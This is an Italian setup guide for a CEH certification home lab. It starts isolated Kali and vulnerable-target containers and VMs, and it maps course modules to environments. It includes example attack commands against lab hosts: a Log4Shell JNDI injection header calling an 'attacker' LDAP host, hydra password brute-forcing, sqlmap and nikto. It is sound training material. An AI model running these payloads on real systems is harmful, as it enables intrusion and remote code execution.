# CEHv13 Home Lab — guida di setup (reale, facile)

Qui i laboratori girano **davvero**: una macchina attaccante Kali e target vulnerabili che partono
con **un comando** sulla tua macchina. Tutto in **rete isolata**: attacca SOLO le macchine di questo lab.

> Una pagina web non può avviare VM/container da sola (limite del browser). Questi file sì:
> sono infrastruttura-come-codice che **crea e configura** le macchine. L'app ti dice, per ogni lab,
> cosa avviare e quale comando lanciare; i comandi sono **reali** e l'output nell'app è l'**output atteso**.

---

## Via 0 — GUI (la più facile)

Doppio clic su **`CEH-Lab.bat`**: si apre il **CEHv13 Lab Manager**, una finestra con i pulsanti
*Avvia Docker · Avvia lab · Shell Kali · apri DVWA/Juice/Mutillidae · App quiz*.
Scegli nel menu a tendina **cosa avviare** (solo Metasploitable = download minimo).
(Equivale ai comandi sotto; richiede comunque Docker Desktop.)

## Via 1 — Lab in container (riga di comando)

Serve solo **Docker Desktop**. Poi, nella cartella del progetto:

```powershell
.\lab.ps1 up        # avvia Kali attaccante + target base (la prima volta scarica le immagini)
.\lab.ps1 full      # avvia ANCHE: SNMP, DNS/AXFR, Log4Shell, OpenVAS (pesante, OpenVAS sincronizza i feed)
.\lab.ps1 attack    # apre la shell nel Kali attaccante
.\lab.ps1 gui       # apre la GUI
.\lab.ps1 down      # ferma tutto
```

Target aggiuntivi del profilo `full` (raggiungibili per nome dal Kali):

| Target       | Lab coperto                         | Comando di esempio                         |
|--------------|-------------------------------------|--------------------------------------------|
| `snmptarget` | Enumeration SNMP                    | `snmpwalk -v2c -c public snmptarget`       |
| `dns`        | DNS Zone Transfer (AXFR)            | `dig axfr cehlab.local @dns`               |
| `log4shell`  | Log4Shell / RCE (CVE-2021-44228)    | `curl http://log4shell:8080 -H 'X-Api-Version: ${jndi:ldap://attacker:1389/a}'` |
| `openvas`    | Vulnerability Analysis (OpenVAS)    | UI https://localhost:9392 (admin/admin)    |

Il Kali ora include anche **Metasploit** (`msfconsole`), `responder`, `wpscan`, `onesixtyone`, `nbtscan`, `showmount`, `dnsrecon`, `whois`, `traceroute`.

Dal Kali i target si raggiungono **per nome**:

| Target          | Nome rete        | Da browser (host)      | Credenziali         |
|-----------------|------------------|------------------------|---------------------|
| Metasploitable2 | `metasploitable` | —                      | msfadmin / msfadmin |
| DVWA            | `dvwa`           | http://localhost:8081  | admin / password    |
| Mutillidae      | `mutillidae`     | http://localhost:8083  | —                   |
| Juice Shop      | `juice:3000`     | http://localhost:8082  | —                   |

Esempi **reali** (dalla shell `.\lab.ps1 attack`):
```bash
nmap -sS -sV metasploitable                 # scanning reale di un target reale
enum4linux -a metasploitable                # enumerazione SMB
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt ftp://metasploitable
sqlmap -u "http://mutillidae/index.php?page=user-info.php&username=1&password=1&user-info-php-submit-button=View" --batch --dbs
nikto -h http://dvwa
```
Stop: `.\lab.ps1 down`

---

## Via 2 — VM complete (VirtualBox + Vagrant)

Quando ti serve un **OS reale** (OS discovery vero, sniffing MITM realistico, exploit locali):

```powershell
vagrant up            # Kali (10.10.10.9) + Metasploitable3 (10.10.10.12) su rete privata isolata
vagrant ssh attacker
```
Spegni: `vagrant halt`  ·  Elimina: `vagrant destroy -f`

---

## Mappa dei laboratori → ambiente migliore

| Modulo / Lab                                   | Ambiente reale consigliato                                   |
|------------------------------------------------|--------------------------------------------------------------|
| Footprinting (OSINT, whois, DNS, Sherlock, Recon-ng) | Kali del lab verso **domini TUOI o di test** (es. scanme.nmap.org) |
| Scanning (Nmap, NSE, evasione, Metasploit)     | 🟢 container `metasploitable` — o VM (Via 2)                 |
| Enumeration SMB/SMTP/SNMP/NFS/DNS              | 🟢 container `metasploitable`                                |
| Enumeration LDAP / NetBIOS (AD)               | VM **GOAD** o Windows Server DC                              |
| Vulnerability Analysis (OpenVAS)              | container **Greenbone/OpenVAS** verso `metasploitable` (vedi sotto) |
| System Hacking — Active Directory             | VM **GOAD** (AS-REP, Kerberoast, spraying reali)            |
| System Hacking — Windows locale (UAC, logs)   | VM **Windows 10/Server** eval (snapshot!)                   |
| Malware (njRAT, JPS, analisi)                 | **VM Windows isolata** con snapshot, **senza rete**         |
| Sniffing (MITM, ARP, MAC flood)               | VM (Via 2): Kali + target sulla stessa rete privata         |
| Social Engineering (SET)                      | Kali del lab verso una tua VM "vittima"                     |
| DoS (flood, mitigazione)                      | Solo rete di lab isolata, verso un TUO target               |
| Session Hijacking (Caido/Hetty)              | 🟢 container `dvwa` + proxy                                  |
| IDS/Firewall/Honeypot (Snort, Cowrie)         | Kali del lab (Snort/Cowrie installabili)                     |
| Web Servers / Web Apps / SQL Injection        | 🟢 container `dvwa` / `mutillidae` / `juice` / `metasploitable` |
| Log4Shell                                     | container vulnerabile dedicato (es. `ghcr.io/.../log4shell-vulnerable-app`) |
| Wireless (WPA2)                               | **Hardware**: adattatore USB monitor+injection + tuo AP di test |
| Mobile (ADB, AndroRAT, AVG)                   | **Android Studio AVD** (emulatore) con ADB                  |
| IoT/OT (Shodan, MQTT, CAN)                     | Shodan (account tuo) · pcap · **vcan** su Linux (CAN virtuale) |
| Cloud (S3, IAM, AADInternals, Trivy)          | **Account free-tier TUO** (AWS/Azure) con risorse di test   |
| Cryptography (OpenSSL, CyberChef, VeraCrypt)  | Tool locali / Kali del lab                                   |

🟢 = parte con `.\lab.ps1 up`. Gli altri richiedono VM/emulatore/cloud/hardware: sono indicati nell'app.

### OpenVAS rapido (opzionale)
```powershell
docker run -d -p 9392:9392 --name openvas --network cehlab mikesplain/openvas
# poi apri https://localhost:9392 (admin/admin) e scansiona l'host "metasploitable"
```

### Android emulator (Mobile)
Installa **Android Studio** → crea un AVD → abilita ADB:
```powershell
adb connect 127.0.0.1:5555
adb shell
```

---

## Sicurezza del lab
- Snapshot delle VM prima di ogni sessione: ripristino in 10 secondi.
- Mai bridge verso la rete di casa/ufficio per i target vulnerabili e il malware.
- Malware: solo VM senza rete, con snapshot, niente cartelle condivise.
- Attacca solo le macchine di questo lab o risorse tue di test.
